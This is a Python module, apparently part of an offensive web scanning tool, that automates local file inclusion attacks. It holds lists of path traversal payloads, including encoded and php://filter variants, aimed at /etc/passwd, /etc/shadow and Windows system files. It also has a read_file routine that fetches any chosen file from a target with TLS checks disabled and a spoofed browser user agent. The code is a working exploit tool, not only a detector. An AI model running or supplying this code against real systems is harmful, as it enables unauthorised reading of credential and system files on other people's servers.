# ============================================================================
# FILE: frieza/modules/lfi.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class LFI:
    """
    Advanced Local File Inclusion detection module.
    Tests multiple traversal techniques and file access methods.
    """
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # LFI payloads with different techniques
        self.unix_files = {
            '/etc/passwd': [
                '../../../../etc/passwd',
                '../../../../../etc/passwd',
                '../../../../../../etc/passwd',
                '../../../../../../../etc/passwd',
                '/etc/passwd',
                'etc/passwd',
                '....//....//....//etc/passwd',
                '..%2F..%2F..%2Fetc%2Fpasswd',
                '..%252F..%252F..%252Fetc%252Fpasswd',
                '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
                'php://filter/convert.base64-encode/resource=/etc/passwd'
            ],
            '/etc/shadow': [
                '../../../../etc/shadow',
                '../../../../../etc/shadow',
                '/etc/shadow'
            ]
        }
        
        self.windows_files = {
            'C:\\Windows\\win.ini': [
                '..\\..\\..\\..\\windows\\win.ini',
                '..\\..\\..\\..\\..\\windows\\win.ini',
                'C:\\Windows\\win.ini',
                'C:/Windows/win.ini',
                '....\\\\....\\\\....\\\\windows\\\\win.ini'
            ],
            'C:\\Windows\\System32\\drivers\\etc\\hosts': [
                '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
                'C:\\Windows\\System32\\drivers\\etc\\hosts'
            ]
        }
        
        # Evidence patterns
        self.evidence = {
            '/etc/passwd': r'root:.*?:0:0:',
            '/etc/shadow': r'root:\$',
            'win.ini': r'\[fonts\]|\[extensions\]',
            'hosts': r'localhost|127\.0\.0\.1'
        }
    
    def check(self):
        """
        Quick check if potentially vulnerable to LFI.
        
        Returns:
            bool: True if potentially vulnerable
        """
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        # Try with file/page parameter
        test_params = ['file', 'page', 'include', 'path', 'doc']
        for param in test_params:
            for payload in self.unix_files['/etc/passwd'][:3]:  # Test first 3
                test_url = f"{self.url}?{param}={payload}"
                if self._test_single_payload(test_url, 'passwd'):
                    return True
        
        # Test existing parameters
        if params:
            for param_name in params.keys():
                if self._test_parameter(param_name):
                    return True
        
        return False
    
    def _test_parameter(self, param_name):
        """Test a specific parameter for LFI."""
        # Try Unix files
        for file_path, payloads in self.unix_files.items():
            for payload in payloads[:3]:  # Test first 3 of each
                modified_url = self._modify_parameter(param_name, payload)
                file_type = 'passwd' if 'passwd' in file_path else 'shadow'
                if self._test_single_payload(modified_url, file_type):
                    return True
        
        # Try Windows files
        for file_path, payloads in self.windows_files.items():
            for payload in payloads[:2]:
                modified_url = self._modify_parameter(param_name, payload)
                file_type = 'win.ini' if 'win.ini' in file_path else 'hosts'
                if self._test_single_payload(modified_url, file_type):
                    return True
        
        return False
    
    def _test_single_payload(self, test_url, file_type):
        """Test a single URL/payload combination."""
        try:
            response = self.session.get(test_url, timeout=10, verify=False)
            
            # Check for file contents
            if file_type in self.evidence:
                pattern = self.evidence[file_type]
                if re.search(pattern, response.text):
                    return True
            
        except Exception:
            pass
        
        return False
    
    def _modify_parameter(self, param_name, payload):
        """Modify a specific parameter with a payload."""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        else:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        return urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
    
    def read_file(self, file_path):
        """
        Attempt to read a specific file.
        
        Args:
            file_path: Path to the file to read
        
        Returns:
            str: File contents or error message
        """
        # Generate traversal payloads for the specific file
        traversal_depths = ['../', '../../', '../../../', '../../../../', '../../../../../']
        
        for depth in traversal_depths:
            payload = f"{depth}{file_path.lstrip('/')}"
            
            try:
                test_url = f"{self.url}?file={payload}"
                response = self.session.get(test_url, timeout=10, verify=False)
                
                # Check if we got file contents
                if len(response.text) > 10 and response.status_code == 200:
                    # Verify it's not an error page
                    if not any(err in response.text.lower() for err in ['not found', 'error', 'forbidden']):
                        return response.text
            except:
                continue
        
        return f"Failed to read {file_path}"